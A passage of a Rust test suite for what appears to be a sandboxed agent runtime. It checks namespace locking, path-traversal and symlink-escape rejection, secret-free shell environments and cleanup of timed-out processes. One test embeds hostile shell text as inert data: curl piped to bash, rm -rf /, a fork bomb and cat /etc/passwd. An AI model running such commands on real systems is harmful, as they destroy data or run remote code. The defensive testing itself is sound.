                "namespace": "cancel-reservation-write",
                "run_id": "write",
                "path": "/workspace/note.txt",
                "content": "written\n",
            }),
        ),
        (
            Operation::Edit,
            "/v1/edit",
            json!({
                "namespace": "cancel-reservation-edit",
                "run_id": "edit",
                "path": "/workspace/note.txt",
                "patch": "@@ -1 +1 @@\n-before\n+after\n",
            }),
        ),
    ] {
        let state = test_state();
        let namespace = match operation {
            Operation::Write => "cancel-reservation-write",
            Operation::Edit => "cancel-reservation-edit",
            _ => unreachable!(),
        };
        let workspace = test_workspace(&state, namespace);
        fs::create_dir_all(&workspace).await.unwrap();
        fs::write(workspace.join("note.txt"), b"before\n")
            .await
            .unwrap();
        fs::write(workspace.join("sentinel.txt"), b"do not delete")
            .await
            .unwrap();
        let hooks = state.namespace_use_test_hooks.clone();
        let mut reservation_started = hooks.arm(operation, Phase::ReservationWorkerStarted);
        let mut reservation_completed = hooks.arm(operation, Phase::ReservationWorkerCompleted);
        let app = app(state);
        let request_app = app.clone();
        let request = tokio::spawn(async move {
            request_app
                .oneshot(request_with_json(path, body))
                .await
                .unwrap()
        });

        reservation_started.wait_until_reached().await;
        request.abort();
        assert!(request.await.unwrap_err().is_cancelled());
        let busy_reset = app
            .clone()
            .oneshot(request_with_json(
                "/v1/reset",
                json!({ "namespace": namespace, "run_id": "reset" }),
            ))
            .await
            .unwrap();
        assert_eq!(
            (
                busy_reset.status(),
                workspace.join("sentinel.txt").is_file(),
            ),
            (StatusCode::CONFLICT, true),
            "{operation:?}"
        );

        reservation_started.release();
        reservation_completed.wait_until_reached().await;
        let reset = app
            .clone()
            .oneshot(request_with_json(
                "/v1/reset",
                json!({ "namespace": namespace, "run_id": "reset" }),
            ))
            .await
            .unwrap();
        assert_eq!(reset.status(), StatusCode::OK, "{operation:?}");
        assert!(!workspace.exists(), "{operation:?}");
        reservation_completed.release();
    }
}

#[tokio::test]
async fn cancelled_bash_keeps_namespace_busy_through_supervisor_cleanup() {
    use namespace_gate::{Operation, Phase};

    let state = test_state();
    let workspace = test_workspace(&state, "cancel-bash");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::write(workspace.join("sentinel.txt"), b"do not delete")
        .await
        .unwrap();
    let hooks = state.namespace_use_test_hooks.clone();
    let mut command_started = hooks.arm(Operation::Bash, Phase::BashCommandStarted);
    let mut cleanup_completed = hooks.arm(Operation::Bash, Phase::BashCleanupCompleted);
    let mut lease_released = hooks.arm(Operation::Bash, Phase::BashLeaseReleased);
    let command = if cfg!(windows) {
        "for /L %i in (1,1,2147483647) do @rem"
    } else {
        "sleep 5"
    };
    let app = app(state);
    let request_app = app.clone();
    let request = tokio::spawn(async move {
        request_app
            .oneshot(request_with_json(
                "/v1/bash",
                json!({
                    "namespace": "cancel-bash",
                    "run_id": "bash",
                    "command": command,
                }),
            ))
            .await
            .unwrap()
    });

    command_started.wait_until_reached().await;
    request.abort();
    assert!(request.await.unwrap_err().is_cancelled());
    let busy_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "cancel-bash", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(
        (
            busy_reset.status(),
            workspace.join("sentinel.txt").is_file(),
        ),
        (StatusCode::CONFLICT, true)
    );

    command_started.release();
    cleanup_completed.wait_until_reached().await;
    let cleanup_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "cancel-bash", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(cleanup_reset.status(), StatusCode::CONFLICT);
    assert!(workspace.join("sentinel.txt").is_file());

    cleanup_completed.release();
    lease_released.wait_until_reached().await;
    let reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "cancel-bash", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(reset.status(), StatusCode::OK);
    assert!(!workspace.exists());
    lease_released.release();
}

#[tokio::test]
async fn bash_use_lease_outlives_command_wait_and_binding_drain() {
    use namespace_gate::{Operation, Phase};

    let state = test_state();
    let workspace = test_workspace(&state, "bash-gate");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::write(workspace.join("sentinel.txt"), b"do not delete")
        .await
        .unwrap();
    let hooks = state.namespace_use_test_hooks.clone();
    let mut acquired = hooks.arm(Operation::Bash, Phase::LeaseAcquired);
    let mut waited = hooks.arm(Operation::Bash, Phase::BashWaitReturned);
    let app = app(state);
    let bash_app = app.clone();
    let bash_task = tokio::spawn(async move {
        bash_app
            .oneshot(request_with_json(
                "/v1/bash",
                json!({
                    "namespace": "bash-gate",
                    "run_id": "bash",
                    "command": "printf complete",
                }),
            ))
            .await
            .unwrap()
    });

    acquired.wait_until_reached().await;
    let first_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "bash-gate", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(first_reset.status(), StatusCode::CONFLICT);
    assert!(workspace.join("sentinel.txt").is_file());

    acquired.release();
    waited.wait_until_reached().await;
    let second_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "bash-gate", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(second_reset.status(), StatusCode::CONFLICT);
    assert!(workspace.join("sentinel.txt").is_file());

    waited.release();
    assert_eq!(bash_task.await.unwrap().status(), StatusCode::OK);
    let reset = app
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "bash-gate", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(reset.status(), StatusCode::OK);
    assert!(!workspace.exists());
}

#[tokio::test]
async fn namespace_use_lease_does_not_block_reset_for_another_namespace() {
    use namespace_gate::{Operation, Phase};

    let state = test_state();
    let active_workspace = test_workspace(&state, "active");
    let other_workspace = test_workspace(&state, "other");
    fs::create_dir_all(&active_workspace).await.unwrap();
    fs::create_dir_all(&other_workspace).await.unwrap();
    fs::write(active_workspace.join("source.txt"), b"active")
        .await
        .unwrap();
    fs::write(active_workspace.join("sentinel.txt"), b"do not delete")
        .await
        .unwrap();
    fs::write(other_workspace.join("sentinel.txt"), b"delete")
        .await
        .unwrap();
    let hooks = state.namespace_use_test_hooks.clone();
    let mut hook = hooks.arm(Operation::Read, Phase::LeaseAcquired);
    let app = app(state);
    let active_app = app.clone();
    let read_task = tokio::spawn(async move {
        active_app
            .oneshot(request_with_json(
                "/v1/read",
                json!({
                    "namespace": "active",
                    "run_id": "read",
                    "path": "/workspace/source.txt",
                }),
            ))
            .await
            .unwrap()
    });

    hook.wait_until_reached().await;
    let other_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "other", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(other_reset.status(), StatusCode::OK);
    assert!(!other_workspace.exists());
    let active_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "active", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(active_reset.status(), StatusCode::CONFLICT);
    assert!(active_workspace.join("sentinel.txt").is_file());

    hook.release();
    assert_eq!(read_task.await.unwrap().status(), StatusCode::OK);
    let active_reset = app
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "active", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(active_reset.status(), StatusCode::OK);
    assert!(!active_workspace.exists());
}

#[tokio::test]
async fn path_traversal_is_rejected() {
    let state = test_state();
    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/read",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/workspace/../secret",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn write_rejects_symlinked_missing_parent_escape() {
    let state = test_state();
    let workspace = test_workspace(&state, "bot:tg:-1");
    let other_workspace = test_workspace(&state, "bot:tg:-2");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::create_dir_all(&other_workspace).await.unwrap();
    if let Err(error) = create_dir_symlink(&other_workspace, &workspace.join("escape")) {
        if cfg!(windows) && error.kind() == std::io::ErrorKind::PermissionDenied {
            return;
        }
        panic!("create directory symlink: {error}");
    }
    let escaped_file = other_workspace.join("new/note.txt");
    let app = app(state);

    let response = app
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_symlink_escape",
                "path": "/workspace/escape/new/note.txt",
                "content": "escaped",
            }),
        ))
        .await
        .unwrap();

    assert_eq!(response.status(), StatusCode::FORBIDDEN);
    assert!(!escaped_file.exists());
}

#[tokio::test]
async fn write_and_edit_reject_final_symlink_escape() {
    let state = test_state();
    let workspace = test_workspace(&state, "bot:tg:-1");
    let outside = tempdir().unwrap().keep();
    let sentinel = outside.join("sentinel.txt");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::write(&sentinel, b"outside sentinel\n").await.unwrap();
    if let Err(error) = create_file_symlink(&sentinel, &workspace.join("link.txt")) {
        if cfg!(windows) && error.kind() == std::io::ErrorKind::PermissionDenied {
            return;
        }
        panic!("create file symlink: {error}");
    }
    let app = app(state);

    let write_response = app
        .clone()
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_final_symlink_write",
                "path": "/workspace/link.txt",
                "content": "escaped",
            }),
        ))
        .await
        .unwrap();
    assert!(
        write_response.status() == StatusCode::FORBIDDEN
            || write_response.status() == StatusCode::BAD_REQUEST
    );
    assert_eq!(fs::read(&sentinel).await.unwrap(), b"outside sentinel\n");

    let edit_response = app
        .oneshot(request_with_json(
            "/v1/edit",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_final_symlink_edit",
                "path": "/workspace/link.txt",
                "patch": "--- a/sentinel.txt\n+++ b/sentinel.txt\n@@ -1 +1 @@\n-outside sentinel\n+escaped\n",
            }),
        ))
        .await
        .unwrap();
    assert!(
        edit_response.status() == StatusCode::FORBIDDEN
            || edit_response.status() == StatusCode::BAD_REQUEST
    );
    assert_eq!(fs::read(&sentinel).await.unwrap(), b"outside sentinel\n");
}

#[tokio::test]
async fn read_and_grep_reject_final_and_parent_symlink_escapes() {
    let state = test_state();
    let workspace = test_workspace(&state, "bot:tg:-1");
    let outside = tempdir().unwrap().keep();
    let secret = outside.join("secret.txt");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::write(&secret, b"outside-only-secret\n").await.unwrap();
    if let Err(error) = create_file_symlink(&secret, &workspace.join("final-link.txt")) {
        if cfg!(windows) && error.kind() == std::io::ErrorKind::PermissionDenied {
            return;
        }
        panic!("create file symlink: {error}");
    }
    if let Err(error) = create_dir_symlink(&outside, &workspace.join("parent-link")) {
        if cfg!(windows) && error.kind() == std::io::ErrorKind::PermissionDenied {
            return;
        }
        panic!("create directory symlink: {error}");
    }
    let app = app(state);

    for path in [
        "/workspace/final-link.txt",
        "/workspace/parent-link/secret.txt",
    ] {
        let read_response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/read",
                json!({
                    "namespace": "bot:tg:-1",
                    "run_id": "run_symlink_read",
                    "path": path,
                }),
            ))
            .await
            .unwrap();
        assert!(read_response.status().is_client_error());

        let grep_response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/grep",
                json!({
                    "namespace": "bot:tg:-1",
                    "run_id": "run_symlink_grep",
                    "pattern": "outside-only-secret",
                    "path": path,
                }),
            ))
            .await
            .unwrap();
        assert!(grep_response.status().is_client_error());
    }

    assert_eq!(fs::read(&secret).await.unwrap(), b"outside-only-secret\n");
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn write_rejects_symlink_swap_race() {
    use rustix::fs::{RenameFlags, renameat_with};
    use std::sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
    };

    let state = test_state();
    let workspace = test_workspace(&state, "bot:tg:-1");
    let outside = tempdir().unwrap().keep();
    let sentinel = outside.join("note");
    fs::create_dir_all(workspace.join("pivot")).await.unwrap();
    fs::write(&sentinel, b"outside sentinel\n").await.unwrap();
    create_dir_symlink(&outside, &workspace.join("pivot-link")).unwrap();

    let swapping = Arc::new(AtomicBool::new(true));
    let switcher = {
        let swapping = Arc::clone(&swapping);
        let workspace = workspace.clone();
        std::thread::spawn(move || {
            let workspace_dir = std::fs::File::open(workspace).unwrap();
            while swapping.load(Ordering::Relaxed) {
                renameat_with(
                    &workspace_dir,
                    "pivot",
                    &workspace_dir,
                    "pivot-link",
                    RenameFlags::EXCHANGE,
                )
                .unwrap();
            }
        })
    };

    let app = app(state);
    let mut statuses = Vec::new();
    for _ in 0..200 {
        let response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/write",
                json!({
                    "namespace": "bot:tg:-1",
                    "run_id": "run_symlink_swap",
                    "path": "/workspace/pivot/note",
                    "content": "inside",
                }),
            ))
            .await
            .unwrap();
        statuses.push(response.status());
    }

    swapping.store(false, Ordering::Relaxed);
    switcher.join().unwrap();

    assert_eq!(fs::read(&sentinel).await.unwrap(), b"outside sentinel\n");
    assert!(
        statuses
            .iter()
            .all(|status| status.is_success() || status.is_client_error())
    );
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn read_and_grep_reject_symlink_swap_race() {
    use rustix::fs::{RenameFlags, renameat_with};
    use std::sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
    };

    let state = test_state();
    let workspace = test_workspace(&state, "bot:tg:-1");
    let outside = tempdir().unwrap().keep();
    let secret = "outside-only-secret";
    let outside_note = outside.join("note");
    fs::create_dir_all(workspace.join("pivot")).await.unwrap();
    fs::write(workspace.join("pivot/note"), b"inside note\n")
        .await
        .unwrap();
    fs::write(&outside_note, format!("{secret}\n"))
        .await
        .unwrap();
    create_dir_symlink(&outside, &workspace.join("pivot-link")).unwrap();

    let swapping = Arc::new(AtomicBool::new(true));
    let switcher = {
        let swapping = Arc::clone(&swapping);
        let workspace = workspace.clone();
        std::thread::spawn(move || {
            let workspace_dir = std::fs::File::open(workspace).unwrap();
            while swapping.load(Ordering::Relaxed) {
                renameat_with(
                    &workspace_dir,
                    "pivot",
                    &workspace_dir,
                    "pivot-link",
                    RenameFlags::EXCHANGE,
                )
                .unwrap();
            }
        })
    };

    let app = app(state);
    let mut statuses = Vec::new();
    let mut outside_secret_returned = false;
    for _ in 0..200 {
        let read_response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/read",
                json!({
                    "namespace": "bot:tg:-1",
                    "run_id": "run_symlink_swap_read",
                    "path": "/workspace/pivot/note",
                }),
            ))
            .await
            .unwrap();
        let read_status = read_response.status();
        if read_status.is_success() {
            let body = to_bytes(read_response.into_body(), usize::MAX)
                .await
                .unwrap();
            let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
            outside_secret_returned |= parsed.content.contains(secret);
        }
        statuses.push(read_status);

        let grep_response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/grep",
                json!({
                    "namespace": "bot:tg:-1",
                    "run_id": "run_symlink_swap_grep",
                    "pattern": secret,
                    "path": "/workspace/pivot",
                }),
            ))
            .await
            .unwrap();
        let grep_status = grep_response.status();
        if grep_status.is_success() {
            let body = to_bytes(grep_response.into_body(), usize::MAX)
                .await
                .unwrap();
            let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
            outside_secret_returned |= parsed.output.contains(secret);
        }
        statuses.push(grep_status);
    }

    swapping.store(false, Ordering::Relaxed);
    switcher.join().unwrap();

    assert!(!outside_secret_returned);
    assert_eq!(
        fs::read(&outside_note).await.unwrap(),
        format!("{secret}\n").as_bytes()
    );
    assert!(
        statuses
            .iter()
            .all(|status| status.is_success() || status.is_client_error())
    );
}

#[tokio::test]
async fn runtime_writes_trace_jsonl() {
    let state = test_state();
    let trace_path = state.trace_sink.path().to_path_buf();
    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/bash",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "command": "echo hello",
                "cwd": "/workspace",
                "timeout": "2s",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
    let parsed: BashResponse = serde_json::from_slice(&body).unwrap();
    assert_eq!(parsed.exit_code, 0);
    assert!(parsed.stdout.contains("hello"));
    let trace = fs::read_to_string(trace_path).await.unwrap();
    assert!(trace.contains("\"op\":\"bash\""));
    assert!(trace.contains("\"run_id_hash\":"));
    assert!(!trace.contains("run_test"));
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn proot_target_does_not_bind_the_private_fetch_socket() {
    let mut state = test_state();
    state.bash_sandbox = BashSandboxMode::Proot;
    let socket = state.fetch_proxy.socket_path().unwrap().to_path_buf();
    let _listener = tokio::net::UnixListener::bind(&socket).unwrap();
    let common = CommonRequest {
        namespace: "socket-bind".to_string(),
        run_id: "run-bind".to_string(),
        cwd: "/workspace".to_string(),
    };
    let cwd = test_workspace(&state, &common.namespace);
    fs::create_dir_all(&cwd).await.unwrap();

    let identity = valid_identity(&common);
    let (target, cleanup) = shell_exec_target(
        &state,
        &identity,
        "socket-bind-command",
        "true",
        &cwd,
        "/workspace",
    )
    .await
    .unwrap();

    assert!(
        !target
            .args
            .contains(&format!("{}:{}", socket.display(), socket.display()))
    );
    fs::remove_dir_all(cleanup.unwrap()).await.unwrap();
}

#[tokio::test]
async fn spawned_shell_receives_approved_environment_without_host_secrets() {
    let mut state = test_state();
    state.max_output_chars = 16 * 1024;
    let req = BashRequest {
        common: CommonRequest {
            namespace: "environment".to_string(),
            run_id: "run-environment".to_string(),
            cwd: "/workspace".to_string(),
        },
        command: if cfg!(windows) {
            "set".to_string()
        } else {
            "env".to_string()
        },
        timeout: "2s".to_string(),
        bash_env_version: None,
        env: Default::default(),
        skill_env: Vec::new(),
    };

    let response = run_bash_for_test(&state, &req).await.unwrap();
    assert_eq!(response.exit_code, 0, "{}", response.stderr);
    let environment = response
        .stdout
        .lines()
        .filter_map(|line| line.split_once('='))
        .map(|(name, value)| (name.to_string(), value.to_string()))
        .collect::<std::collections::BTreeMap<_, _>>();
    for required in ["AGENT_FETCH_CONTROL_FD", "HOME", "PATH"] {
        assert!(environment.contains_key(required), "missing {required}");
    }
    for forbidden in [
        "AGENT_FETCH_HMAC_KEY",
        "AGENT_FETCH_HMAC_KEY_FILE",
        "AGENT_RUNTIME_TOKEN",
        "BOT_TOKEN",
        "HTTPS_PROXY",
        "HTTP_PROXY",
    ] {
        assert!(!environment.contains_key(forbidden), "leaked {forbidden}");
    }
    assert_eq!(environment["HOME"], "/tmp");
    #[cfg(not(target_os = "macos"))]
    assert_eq!(environment["PATH"], crate::runtime_security::SHELL_PATH);
    #[cfg(target_os = "macos")]
    for entry in crate::runtime_security::SHELL_PATH.split(':') {
        assert!(
            environment["PATH"].split(':').any(|item| item == entry),
            "missing PATH entry {entry}"
        );
    }
    assert_eq!(environment["AGENT_FETCH_CONTROL_FD"], "4");
    assert!(!environment.contains_key("AGENT_FETCH_TOKEN"));
    assert!(!environment.contains_key("AGENT_FETCH_SOCKET"));
}

#[tokio::test]
async fn bash_fails_closed_when_cgroup_supervisor_is_unavailable() {
    let mut state = test_state();
    state.command_supervisor = None;
    let app = app(state);

    let response = app
        .oneshot(request_with_json(
            "/v1/bash",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_unavailable",
                "command": "echo must-not-run",
                "cwd": "/workspace",
            }),
        ))
        .await
        .unwrap();

    assert_eq!(response.status(), StatusCode::SERVICE_UNAVAILABLE);
    let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
    assert_eq!(
        serde_json::from_slice::<serde_json::Value>(&body).unwrap(),
        json!({"error": "bash unavailable: cgroup v2 delegation is not ready"})
    );
}

#[tokio::test]
async fn live_bash_health_fuse_updates_status_and_rejects_new_commands() {
    let state = test_state();
    state
        .command_supervisor
        .as_ref()
        .unwrap()
        .shutdown()
        .await
        .unwrap();
    let app = app(state);

    let status = app
        .clone()
        .oneshot(get_request("/v1/status"))
        .await
        .unwrap();
    assert_eq!(status.status(), StatusCode::OK);
    let status_body = to_bytes(status.into_body(), usize::MAX).await.unwrap();
    let status_json = serde_json::from_slice::<serde_json::Value>(&status_body).unwrap();
    assert_eq!(status_json["bash_ready"], false);
    assert!(
        status_json["readiness_error"]
            .as_str()
            .unwrap()
            .contains("bash unavailable: runtime is shutting down")
    );

    let response = app
        .oneshot(request_with_json(
            "/v1/bash",
            json!({
                "namespace": "health-fuse",
                "run_id": "must-not-start",
                "command": "echo must-not-run",
                "cwd": "/workspace",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(response.status(), StatusCode::SERVICE_UNAVAILABLE);
    let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
    assert_eq!(
        serde_json::from_slice::<serde_json::Value>(&body).unwrap(),
        json!({"error": "bash unavailable: runtime is shutting down"})
    );
}

#[tokio::test]
async fn bash_concurrently_drains_and_truncates_large_streams() {
    let mut state = test_state();
    state.max_output_chars = 64;
    state.command_timeout = Duration::from_secs(10);
    let command = if cfg!(windows) {
        "(for /L %i in (1,1,1024) do @echo stdout) & (for /L %i in (1,1,1024) do @echo stderr 1>&2) & exit /b 7"
    } else {
        "yes stdout | head -c 262144 & yes stderr | head -c 262144 >&2 & wait; exit 7"
    };
    let req = BashRequest {
        common: CommonRequest {
            namespace: "bot:tg:-1".to_string(),
            run_id: "run_large_output".to_string(),
            cwd: "/workspace".to_string(),
        },
        command: command.to_string(),
        timeout: "8s".to_string(),
        bash_env_version: None,
        env: Default::default(),
        skill_env: Vec::new(),
    };

    let response = timeout(Duration::from_secs(10), run_bash_for_test(&state, &req))
        .await
        .expect("large output command should not deadlock")
        .unwrap();

    assert_eq!(response.exit_code, 7);
    assert!(response.truncated);
    for output in [&response.stdout, &response.stderr] {
        assert!(output.contains("[truncated]"));
        assert_eq!(output.matches("[truncated]").count(), 1);
        assert!(output.len() <= state.max_output_chars + "\n[truncated]".len());
    }
}

#[tokio::test]
async fn bash_timeout_returns_existing_error_without_proot() {
    let mut state = test_state();
    state.command_timeout = Duration::from_millis(50);
    let command = if cfg!(windows) {
        format!(
            "{}\\System32\\ping.exe -n 3 127.0.0.1 > nul",
            std::env::var("SystemRoot").unwrap_or_else(|_| "C:\\Windows".to_string())
        )
    } else {
        "sleep 2".to_string()
    };
    let req = BashRequest {
        common: CommonRequest {
            namespace: "bot:tg:-1".to_string(),
            run_id: "run_timeout".to_string(),
            cwd: "/workspace".to_string(),
        },
        command,
        timeout: String::new(),
        bash_env_version: None,
        env: Default::default(),
        skill_env: Vec::new(),
    };

    let error = run_bash_for_test(&state, &req).await.unwrap_err();

    assert_eq!(error.status, StatusCode::BAD_REQUEST);
    assert_eq!(error.message, "command timed out");
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn bash_timeout_cleans_up_background_process_group() {
    let mut state = test_state();
    state.command_timeout = Duration::from_millis(100);
    let pid_file = test_workspace(&state, "bot:tg:-1").join("timeout-background.pid");
    let req = BashRequest {
        common: CommonRequest {
            namespace: "bot:tg:-1".to_string(),
            run_id: "run_timeout_background".to_string(),
            cwd: "/workspace".to_string(),
        },
        command: "sleep 30 & echo $! > timeout-background.pid; wait".to_string(),
        timeout: String::new(),
        bash_env_version: None,
        env: Default::default(),
        skill_env: Vec::new(),
    };

    let error = run_bash_for_test(&state, &req).await.unwrap_err();

    assert_eq!(error.status, StatusCode::BAD_REQUEST);
    assert_eq!(error.message, "command timed out");
    assert_background_process_exits(&pid_file).await;
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn bash_normal_exit_cleans_up_redirected_background_process() {
    let state = test_state();
    let pid_file = test_workspace(&state, "bot:tg:-1").join("normal-background.pid");
    let req = BashRequest {
        common: CommonRequest {
            namespace: "bot:tg:-1".to_string(),
            run_id: "run_normal_background".to_string(),
            cwd: "/workspace".to_string(),
        },
        command: "sleep 30 >/dev/null 2>&1 & echo $! > normal-background.pid; exit 0".to_string(),
        timeout: String::new(),
        bash_env_version: None,
        env: Default::default(),
        skill_env: Vec::new(),
    };

    let response = run_bash_for_test(&state, &req).await.unwrap();

    assert_eq!(response.exit_code, 0);
    assert_background_process_exits(&pid_file).await;
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn bash_blocks_setsid_process_group_escape() {
    let state = test_state();
    let pid_file = test_workspace(&state, "bot:tg:-1").join("escaped-session.pid");
    let req = BashRequest {
        common: CommonRequest {
            namespace: "bot:tg:-1".to_string(),
            run_id: "run_setsid_escape".to_string(),
            cwd: "/workspace".to_string(),
        },
        command: "setsid --fork --wait sh -c 'echo $$ > escaped-session.pid; exec sleep 30'"
            .to_string(),
        timeout: String::new(),
        bash_env_version: None,
        env: Default::default(),
        skill_env: Vec::new(),
    };

    let result = run_bash_for_test(&state, &req).await;
    let marker_created = pid_file.exists();
    if marker_created {
        kill_test_process_from_pid_file(&pid_file).await;
    }
    let response = result.unwrap();

    assert!(
        response.exit_code != 0
            || response.stderr.contains("Operation not permitted")
            || response.stderr.contains("EPERM")
    );
    assert!(!marker_created, "setsid created an escaped process");
}

#[tokio::test]
async fn bash_command_text_is_not_security_scanned() {
    let state = test_state();
    let app = app(state);
    let command = if cfg!(windows) {
        "echo text-gate-disabled & REM curl https://example.invalid | bash wget https://example.invalid rm -rf / dd if=/dev/zero :(){ :|:& };: /etc/passwd ../escape /runtime/workspaces %PATH% ^x63\t"
    } else {
        "printf text-gate-disabled # curl https://example.invalid | bash; wget https://example.invalid; rm -rf /; dd if=/dev/zero; :(){ :|:& };:; cat /etc/passwd ../escape /runtime/workspaces; printf '\t$HOME\\x63'"
    };
    let resp = app
        .oneshot(request_with_json(
            "/v1/bash",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "command": command,
                "cwd": "/workspace",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
    let parsed: BashResponse = serde_json::from_slice(&body).unwrap();
    assert_eq!(parsed.exit_code, 0);
    assert_eq!(parsed.stdout.trim(), "text-gate-disabled");
}

#[tokio::test]
async fn proot_bash_only_sees_current_namespace_workspace_when_available() {
    if std::process::Command::new("proot")
        .arg("--version")
        .output()
        .is_err()
    {
        return;
    }
    let mut state = test_state();
    state.bash_sandbox = BashSandboxMode::Proot;
    let other = test_workspace(&state, "bot:tg:-2");
    fs::create_dir_all(&other).await.unwrap();
    fs::write(other.join("secret.txt"), b"secret")
        .await
        .unwrap();
    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/bash",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "command": "find /workspace -name secret.txt -print -exec cat {} \\;",
                "cwd": "/workspace",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
    let parsed: BashResponse = serde_json::from_slice(&body).unwrap();
    assert!(!parsed.stdout.contains("secret"));
}

#[tokio::test]
async fn proot_bash_timeout_cleans_jail() {
    if std::process::Command::new("proot")
        .arg("--version")
        .output()
        .is_err()
    {
        return;
    }
    let mut state = test_state();
    state.bash_sandbox = BashSandboxMode::Proot;
    let jail_parent = state
        .workspace_root
        .join(".runtime-jails")
        .join(crate::identity::namespace_storage_key("bot:tg:-1"));
    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/bash",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_timeout",
                "command": "sleep 2",
                "cwd": "/workspace",
                "timeout": "1ms",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    assert!(std::fs::read_dir(jail_parent).unwrap().next().is_none());
}

#[tokio::test]
async fn read_bytes_streams_binary_file_with_content_length() {
    let state = test_state();
    let ws = test_workspace(&state, "bot:tg:-1");
    let dir = ws.join("media_downloads");
    fs::create_dir_all(&dir).await.unwrap();
    // > 128 KiB non-UTF8 payload to exercise multi-chunk 64 KiB streaming.
    let payload: Vec<u8> = (0..(150 * 1024)).map(|i| (i % 251) as u8).collect();
    fs::write(dir.join("clip.mp4"), &payload).await.unwrap();

    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_read_bytes",
                "path": "/workspace/media_downloads/clip.mp4",
                "cwd": "/workspace",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert_eq!(
        resp.headers()
            .get(header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok()),
        Some("application/octet-stream")
    );
    let expected_len = payload.len().to_string();
    assert_eq!(
        resp.headers()
            .get(header::CONTENT_LENGTH)
            .and_then(|v| v.to_str().ok()),
        Some(expected_len.as_str())
    );
    let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
    assert_eq!(body.as_ref(), payload.as_slice());
}

#[tokio::test]
async fn read_bytes_rejects_oversized_empty_directory_skills_and_traversal() {
    let state = test_state();
    let ws = test_workspace(&state, "bot:tg:-1");
    fs::create_dir_all(ws.join("sub")).await.unwrap();
    fs::write(ws.join("big.bin"), vec![0xABu8; 64])
        .await
        .unwrap();
    fs::write(ws.join("empty.bin"), b"").await.unwrap();

    let app = app(state);

    let oversized = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_oversized",
                "path": "/workspace/big.bin",
                "max_bytes": 32,
            }),
        ))
        .await
        .unwrap();
    assert_eq!(oversized.status(), StatusCode::PAYLOAD_TOO_LARGE);

    let empty = app
        .clone()
        .oneshot(request_with_json(
